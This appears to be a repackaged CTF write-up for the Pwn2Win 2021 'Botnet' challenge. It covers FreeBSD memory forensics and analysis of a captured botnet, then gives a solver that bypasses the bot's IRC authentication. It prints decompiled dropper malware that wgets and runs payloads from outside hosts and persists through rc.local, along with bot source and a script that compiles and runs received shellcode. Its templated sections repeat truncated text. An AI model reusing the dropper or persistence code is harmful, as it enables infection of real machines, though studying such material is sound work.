# Botnet - The Final Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2E91A973997EEFEF`
> Repository: justcatthefish/ctf-writeups
> Original path: 2021-05-28-Pwn2Win/botnet-theFinalBypass/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2021-05-28-Pwn2Win/botnet-theFinalBypass/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** 2021 05 28 Pwn 2 Win
**Difficulty:** 

## Description

In this challenge we were given a 2 GB memory dump of a virtual machine supposedly used for testing a botnet. First thing that we had to do was to identify the OS that this memdump was taken from. After taking a quick look at the strings output it was pretty clear that this was taken from a FreeBSD install - very likely FreeBSD 12.1. The next thing we tried to do was to throw it into volatility, but volatility doesn't support freebsd, so what do we do now? We were able to find out that someone has made initial support for freebsd that was present on the freebsd_support branch of volatility, with available support the only thing we were lacking was a volatility profile. That was easy enough t

## Concept

In this challenge we were given a 2 GB memory dump of a virtual machine supposedly used for testing a botnet. First thing that we had to do was to identify the OS that this memdump was taken from. After taking a quick look at the strings output it was pretty clear that this was taken from a FreeBSD install - very likely FreeBSD 12.1. The next thing we tried to do was to throw it into volatility, but volatility doesn't support freebsd, so what do we do now? We were able to find out that someone has made initial support for freebsd that was present on the freebsd_support branch of volatility, with available support the only thing we were lacking was a volatility profile. That was easy enough t

## Objective

Reproduce the documented solution for Botnet - The Final Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analyzing the memory dump
- Analyzing the memory dump (command 2)
- Analyzing the dropper
- Analyzing the botnet script

## Tools

wget, python, pwntools, strings, file, volatility

## Phases

### exfiltration: Analyzing the memory dump

In this challenge we were given a 2 GB memory dump of a virtual machine supposedly used for testing a botnet. First thing that we had to do was to identify the OS that this memdump was taken from. After taking a quick look at the strings output it was pretty clear that this was taken from a FreeBSD install - very likely FreeBSD 12.1. The next thing we tried to do was to throw it into volatility, but volatility doesn't support freebsd, so what do we do now? We were able to find out that someone h

Documented artifact:
» volatility --profile=FreeBSD-12_1-RELEASE-GENERIC-amd64 -f ./lab-server-cbeba6db.vmem freebsd_psaux

Pid Name             Pathname                       Arguments                                                  
941 python2.7        /usr/local/bin/python2.7       python2 crond                                              
836 csh              /bin/csh                       -csh                                                       
831 getty            /usr/libexec/getty             /usr/libexec/getty Pc ttyv7                                
830 getty            /usr/libexec/getty             /usr/libexec/getty Pc ttyv6                                
829 getty            /usr/libexec/getty             /usr/libexec/getty Pc ttyv5                                
828 getty            /usr/libexec/getty             /usr/libexec/getty Pc ttyv4                                
827 getty            /usr/libexec/getty             /usr/libexec/getty Pc ttyv3

**Expected:** output it was pretty clear that this was taken from a FreeBSD install - very likely FreeBSD 12.

### exfiltration: Analyzing the memory dump (command 2)

In this challenge we were given a 2 GB memory dump of a virtual machine supposedly used for testing a botnet. First thing that we had to do was to identify the OS that this memdump was taken from. After taking a quick look at the strings output it was pretty clear that this was taken from a FreeBSD install - very likely FreeBSD 12.1. The next thing we tried to do was to throw it into volatility, but volatility doesn't support freebsd, so what do we do now? We were able to find out that someone h

Documented artifact:
crond.pyt
createRC
wget -O /etc/X11/.crond http://harpa.world/binaries/crond(
crond.pyt
saveDropper

**Expected:** output it was pretty clear that this was taken from a FreeBSD install - very likely FreeBSD 12.

### analysis: Analyzing the dropper

The file located on the server turned out to be python 2.7 bytecode, after decompiling it we were left with this: The program seems to be the "interesting dropper" mentioned in the task description, it knocks on some ports on a server which results in the server giving it a unique hash which can then be used to download backbone.py. The file is then ran with some additional arguments and the program cleans up. To get the so called hash required to download the backbone script the actions had to

```py
import socket, time, os, random
SERVER = 'distribute.epicmilk.com'
MESSAGE = ''

def wait():
    time.sleep(0.5)

def finish():
    os.system('rm crond')

def addtoRC():
    os.system("echo 'python2 /etc/X11/.crond' >> /etc/rc.local")
    wait()
    os.system("echo 'exit 0' >> /etc/rc.local")

def createRC():
    os.system("echo '#!/bin/sh -e' > /etc/rc.local")
    wait()
    os.system('chmod +x /etc/rc.local')

def saveDropper():
    os.system('wget -O /etc/X11/.crond http://harpa.world/binaries/crond')

def downloadMalware(hash):
    os.system('wget -O /etc/X11/.backbone http://butcher.1337.cx/proj/' + hash + '/master/backbone')
    # 726fd5a10983ebc4a76cd32108b594fe http://butcher.1337.cx/proj/726fd5a10983ebc4a76cd32108b594fe/master/backbone

def executeMalware():
    number = random.choice(range(0, 101))
    os.system("python2 /etc/X11/.backbone irc.teleforce.space 1 '#' Backbone" + str(number) + " 'Butcher Botnet Manager' 0 skyn &")
    wait()
    os.system('rm /etc/X11/.backbone')

def checkPersistence():
    if os.path.isfile('/etc/rc.local'):
        rc = open('/etc/rc.local').read()
        if '/etc/X11' not in rc:
            if os.path.isfile('/etc/X11/.crond'):
                os.system("sed -i '$d' /etc/rc.local")
                addtoRC()
            else:
                saveDropper()
                os.system("sed -i '$d' /etc/rc.local")
                addtoRC()
        if not os.path.isfile('/etc/X11/.crond'):
            saveDropper()
    else:
        createRC()
        if os.path.isfile('/etc/X11/.crond'):
            addtoRC()
        else:
            saveDropper()
            addtoRC()

def knockPorts(port1, port2, port3):
    SOCK = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    server = socket.gethostbyname(SERVER)
    print 'Knocking: %s %s %s' % (port1, port2, port3)
    SOCK.sendto(MESSAGE, (server, port1))
    wait()
    SOCK.sendto(MESSAGE, (server, port2))
    wait()
    SOCK.sendto(MESSAGE, (server, port3))
    wait()
    SOCK.close()

def getHash():
    try:
        PAYLOAD = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        PAYLOAD.bind(('0.0.0.0', 1337))
        PAYLOAD.settimeout(5)
        PAYLOAD.listen(1)
        conn, addr = PAYLOAD.accept()
        data = conn.recv(1024).decode('ascii')
        PAYLOAD.close()
        return data
    except:
        pass

knockPorts(1332, 1331, 1337)
hash = getHash()
downloadMalware(hash)
executeMalware()
checkPersistence()
finish()
```

### analysis: Analyzing the botnet script

We fetched the backbone script and started analyzing it: The bot seems to accept the passed cmd arguments and connects to an IRC server. After connecting to the server, it listens for any messages from the IRC server and parses them accordingly to the if statements: if the server ping - pongs the server back if it gets a private message with !abracadabra in it it starts the authentication process if it finds a !cmd in the message it checks if the user has authenticated and if so, parses the comm

```py
#!/usr/bin/python
# -*- coding: utf-8 -*-

import socket
import sys
import time
import subprocess
import random
from manager import *
from attacks import *

class Bot(object):

	servidor = str()
	porta = int()
	canal = str()
	nickname = str()
	realname = str()
	hostname = str()
	ident = str()

	def __init__(self, servidor, porta, canal, nickname, realname, hostname, ident, prefer_ipv6=0):

		if prefer_ipv6:
			if servidor.split(":")[0].isdigit():
				self.servidor = servidor
				ipv6 = 1
			else:
				try:
					self.servidor = socket.getaddrinfo(servidor, None, socket.AF_INET6)[0][4][0]
					ipv6 = 1
				except:
					self.servidor = socket.gethostbyname(servidor)
					ipv6 = 0
		else:
			if servidor.split(".")[0].isdigit():
				self.servidor = servidor
				ipv6 = 0
			else:
				self.servidor = socket.gethostbyname(servidor)
				ipv6 = 0

		self.porta = porta
		self.canal = canal
		self.nickname = nickname
		self.realname = realname
		self.hostname = hostname
		self.ident = ident
		self.authorized = {}
		self.temp = {}
		self.connect(ipv6)
		self.interage()

	def send_data(self, comando):
		self.IRC.send(comando + '\n')

	def readbuffer(self):
		buffer = self.IRC.recv(1337)
		return buffer

	def ping(self):
		self.send_data("PONG :Pong")

	def join(self, canal):
		self.send_data("JOIN " + canal)

	def badcommand(self, nick):
		self.send_data("PRIVMSG " + nick + " :Bad command!")

	def join(self, canal):
		self.send_data("JOIN " + canal)

	def stage1(self, buffer):
		try:
			if "rafael_p" in buffer.split("!")[0] and "rafaeleet0" in buffer.split("!")[1].split("@")[0]:
				if "".join((buffer.split()[0].split("!")[1].split("@")[1].split(".")[-4]) + buffer.split()[0].split("!")[1].split("@")[1].split(".")[-1] + "." + buffer.split()[0].split("!")[1].split("@")[1].split(".")[-2]).encode("hex") == "696e7465726e616c6d6f6e737465722e62757463686572": 
					return 1
				else:
					return 0
			else: 
				return 0
		except: 
			return 0

	def stage2(self, buffer):
		self.IRC.settimeout(2)
		try:
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") +  " :\001WHO\001")
			buffer = self.readbuffer()
			if buffer.split()[1] == "NOTICE" and buffer.split()[3].replace(":","") == "\001YourMasterModaFucka\001":
				self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") +  " :Passwd?")
				buffer = self.readbuffer()
				if buffer.split()[3].replace(":","") == "/FuCkR3b3ll10us":
					self.stage3(buffer)
				else: raise Exception()
			else: raise Exception()
		except:
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :Stage2 fail: https://www.youtube.com/watch?v=ZZ5LpwO-An4 ;) HEY YEY AAEY AAAE YAEYAA")
			self.interage()

	def stage3(self, buffer):
		self.IRC.settimeout(2)
		try:
			opcodes1, opcodes2, resshellcode = shellcode(buffer.split("!")[0].replace(":",""))
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :" + opcodes1)
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :" + opcodes2)
			buffer = self.readbuffer()
			if buffer.split()[3].replace(":","") == resshellcode:
				self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :Authenticated! Have fun Master!")
				self.authorized[buffer.split("!")[0].replace(":","")] = time.time()
				self.interage()
			else: raise Exception()
		except:
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :Stage3 fail: https://www.youtube.com/watch?v=cwhLueAWItA ;) turulululu ah ah ah!")
			self.interage()

	def connect(self, ipv6):

		if ipv6: self.IRC = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
		else: self.IRC = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

		self.IRC.connect((self.servidor, self.porta))
		self.send_data("NICK " + self.nickname)
		self.send_data("USER %s %s %s :%s" % (self.ident, self.hostname, self.servidor, self.realname))

		bufn = 0
		buft = 0
		buftmp = []

		while True:

			if bufn == buft:
				buftmp = self.readbuffer()
				buft = len(buftmp.split("\r\n"))-1
				bufn = 0
			else:
				bufn += 1

			buffer = buftmp.split("\r\n")[bufn]

			if "PING" in buffer.strip("\r\n"):
				resposta = buffer.split()[1].replace(":", "")
				self.send_data("PONG :" + resposta)

			if "MODE " + self.nickname + " :+i" in buffer:
				self.join(self.canal)
				break

	def interage(self):

		self.IRC.settimeout(None)

		while True:

			buffer = self.readbuffer()

			if "PING" in buffer:
				self.ping()

			if "/@" in buffer:
				tempotmp = time.time()
				if self.temp.has_key(buffer.split()[3].replace(":","")):
					if self.temp[buffer.split()[3].replace(":","")][2] == buffer.split("!")[0].replace(":",""):
						if (tempotmp - self.temp[buffer.split()[3].replace(":","")][0]) > 120:
							del self.temp[buffer.split()[3].replace(":","")]
							self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :Expired, add again!")
						else:
							cmd = self.temp[buffer.split()[3].replace(":","")][1].split()[0]
							args = " ".join(buffer.split()
```

**Expected:** irc.teleforce.space 1 '#' BackboneXX 'Butcher Botnet Manager' 0 skyn

### exploitation: Bypassing stage 1

First comes stage1: After a bit of cleaning up the check looks as follows: It checks if our username contains rafaeleet0, if nickname contains rafael_p and if our hostname equals to internalmonster.butcher after a transformation. The first two checks are fairly easy to beat, we just have to log into the IRC server with a username/nickname that contain those phrases and we're good to go. The last check is tricky, it grabs the hostname of our user and transforms it in this manner: Because of the w

```py
def stage1(self, buffer):
		try:
			if "rafael_p" in buffer.split("!")[0] and "rafaeleet0" in buffer.split("!")[1].split("@")[0]:
				if "".join((buffer.split()[0].split("!")[1].split("@")[1].split(".")[-4]) + buffer.split()[0].split("!")[1].split("@")[1].split(".")[-1] + "." + buffer.split()[0].split("!")[1].split("@")[1].split(".")[-2]).encode("hex") == "696e7465726e616c6d6f6e737465722e62757463686572": 
					return 1
				else:
					return 0
			else: 
				return 0
		except: 
			return 0
```

### exploitation: Bypassing stage 1 (command 2)

First comes stage1: After a bit of cleaning up the check looks as follows: It checks if our username contains rafaeleet0, if nickname contains rafael_p and if our hostname equals to internalmonster.butcher after a transformation. The first two checks are fairly easy to beat, we just have to log into the IRC server with a username/nickname that contain those phrases and we're good to go. The last check is tricky, it grabs the hostname of our user and transforms it in this manner: Because of the w

```py
def stage1(buffer):
    username = buffer.split("!")[0]
    nickname = buffer.split("!")[1].split("@")[0]
    hostname = buffer.split()[0].split("!")[1].split("@")[1]

    try:
        if "rafael_p" in nickname and "rafaeleet0" in username:
            tocheck = "".join((hostname.split(".")[-4]) + hostname.split(".")[-1] + "." + hostname.split(".")[-2])
            # if tocheck.encode().hex() == "696e7465726e616c6d6f6e737465722e62757463686572":
            if tocheck.encode('hex') == "696e7465726e616c6d6f6e737465722e62757463686572":
                return 1
            else: 
                return -3
        else: 
            return -2
    except Exception as e: 
        print(e)
        return -1
```

### exploitation: Bypassing stage 1 (command 3)

First comes stage1: After a bit of cleaning up the check looks as follows: It checks if our username contains rafaeleet0, if nickname contains rafael_p and if our hostname equals to internalmonster.butcher after a transformation. The first two checks are fairly easy to beat, we just have to log into the IRC server with a username/nickname that contain those phrases and we're good to go. The last check is tricky, it grabs the hostname of our user and transforms it in this manner: Because of the w

Documented artifact:
?????.internal.?????.butcher.monster -> internalmonster.butcher

### exploitation: Bypassing stage 2

Perform the documented Bypassing stage 2 step.

```py
def stage2(self, buffer):
		self.IRC.settimeout(2)
		try:
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") +  " :\001WHO\001")
			buffer = self.readbuffer()
			if buffer.split()[1] == "NOTICE" and buffer.split()[3].replace(":","") == "\001YourMasterModaFucka\001":
				self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") +  " :Passwd?")
				buffer = self.readbuffer()
				if buffer.split()[3].replace(":","") == "/FuCkR3b3ll10us":
					self.stage3(buffer)
				else: raise Exception()
			else: raise Exception()
		except:
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :Stage2 fail: https://www.youtube.com/watch?v=ZZ5LpwO-An4 ;) HEY YEY AAEY AAAE YAEYAA")
			self.interage()
```

### exploitation: Bypassing stage 3

The shellcode sent from the bot turned out to be x86-64 shellcode that generates a random string. We were able to just wrap the shellcode in a small c program to get the output and pass it back to the bot. After this, we were successfully authenticated and could execute commands.

```py
def stage3(self, buffer):
		self.IRC.settimeout(2)
		try:
			opcodes1, opcodes2, resshellcode = shellcode(buffer.split("!")[0].replace(":",""))
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :" + opcodes1)
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :" + opcodes2)
			buffer = self.readbuffer()
			if buffer.split()[3].replace(":","") == resshellcode:
				self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :Authenticated! Have fun Master!")
				self.authorized[buffer.split("!")[0].replace(":","")] = time.time()
				self.interage()
			else: raise Exception()
		except:
			self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :Stage3 fail: https://www.youtube.com/watch?v=cwhLueAWItA ;) turulululu ah ah ah!")
			self.interage()
```

**Expected:** output and pass it back to the bot.

### analysis: Crafting a payload for the bot

The bot seemed to accept several commands with !cmd: host which would just resolve a hostname for a given IP ping which would just ping the address join pretty clear what it did tmp which seemed to do some parsing and set a value in self.temp By analyzing the handler for the /@ case, it seemed to check for a given entry in self.temp and if everything was correct, it would send the commands straight to the bot's socket allowing us to run IRC commands as the bot if successfully executed. To first

Documented artifact:
!cmd tmp  argument(either #channel or nickname) alias(had to be /@something)

### analysis: Crafting a payload for the bot (command 2)

The bot seemed to accept several commands with !cmd: host which would just resolve a hostname for a given IP ping which would just ping the address join pretty clear what it did tmp which seemed to do some parsing and set a value in self.temp By analyzing the handler for the /@ case, it seemed to check for a given entry in self.temp and if everything was correct, it would send the commands straight to the bot's socket allowing us to run IRC commands as the bot if successfully executed. To first

```py
if "/@" in buffer:
				tempotmp = time.time()
				if self.temp.has_key(buffer.split()[3].replace(":","")):
					if self.temp[buffer.split()[3].replace(":","")][2] == buffer.split("!")[0].replace(":",""):
						if (tempotmp - self.temp[buffer.split()[3].replace(":","")][0]) > 120:
							del self.temp[buffer.split()[3].replace(":","")]
							self.send_data("PRIVMSG " + buffer.split("!")[0].replace(":","") + " :Expired, add again!")
						else:
							cmd = self.temp[buffer.split()[3].replace(":","")][1].split()[0]
							args = " ".join(buffer.split()[4:]) 
							self.send_data(cmd + " " + args)
```

### analysis: Full script

My full solver script below:

```py
from pwn import *
import os

recpt = "Backbone94" # Backbone91/Backbone94/Backbone97 - hosted by organizers
sock = remote('irc.teleforce.space', 1)

sock.sendline('NICK rafael_p0 rafael_p')
sock.sendline('USER rafaeleet0s rafaeleet0s irc.teleforce.space :rafaeleet0s')

cc_template = """
#include 
#include 
#include 

unsigned char code[] = (
	"SHELLCODE_HERE"
);

int main(){
  int r =  mprotect((void *)((int)code & ~4095),  4096, PROT_READ | PROT_WRITE|PROT_EXEC);
  int (*ret)() = (int(*)())code;
  return ret();
}

"""

def sc_compile(shellcode):
    code = cc_template.replace('SHELLCODE_HERE', shellcode)
    os.system('rm -f temp.c temp temp_out')
    f = open('./temp.c', 'w')
    f.write(code)
    f.close()
    os.system('gcc temp.c -fno-stack-protector -z execstack -no-pie -o temp')
    os.system('./temp 0>temp_out')
    rand_code = open('./temp_out', 'r').read()
    os.system('rm -f temp.c temp temp_out')
    return rand_code

bufn = 0
buft = 0
buftmp = []

while True:
    if bufn == buft:
        buftmp = sock.recv(1337)
        buft = len(buftmp.split(b"\r\n"))-1
        bufn = 0
    else:
        bufn += 1

    buffer = buftmp.split(b"\r\n")[bufn]

    if b"PING" in buffer.strip(b"\r\n"):
        resposta = buffer.split()[1].replace(b":", b"")
        sock.sendline(b"PONG :" + resposta)

    if b"MODE" in buffer and b" :+i" in buffer:
        break

sock.recv(1337)
sock.sendline(b'PRIVMSG ' + recpt.encode() + b' :!abracadabra')
print(sock.recvuntil(b'WHO\001\r\n'))
sock.sendline(b'NOTICE ' + recpt.encode() + b' :\001YourMasterModaFucka\001')
print(sock.recvuntil(b'Passwd?\r\n'))
sock.sendline(b'PRIVMSG ' + recpt.encode() + b' :/FuCkR3b3ll10us')
sc1 = sock.recvuntil('\r\n').split(b':')[2][:-2]
sc2 = sock.recvuntil('\r\n').split(b':')[2][:-2]
print("Shellcode:")
shellcode = sc1.decode() + sc2.decode()
print(shellcode)
shellcode_result = sc_compile(shellcode)
sock.sendline(b'PRIVMSG ' + recpt.encode() + b' :' + shellcode_result.encode())
print(sock.recvuntil(b':Authenticated! Have fun Master!\r\n'))
sock.sendline(b'PRIVMSG ' + recpt.encode() + b' :!cmd tmp INVITE nickname /@sz')
sock.sendline(b'PRIVMSG ' + recpt.encode() + b' :/@sz szymex73 # aa aa')
sock.interactive()
```

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2021-05-28-Pwn2Win/botnet-theFinalBypass/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2021-05-28-Pwn2Win/botnet-theFinalBypass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
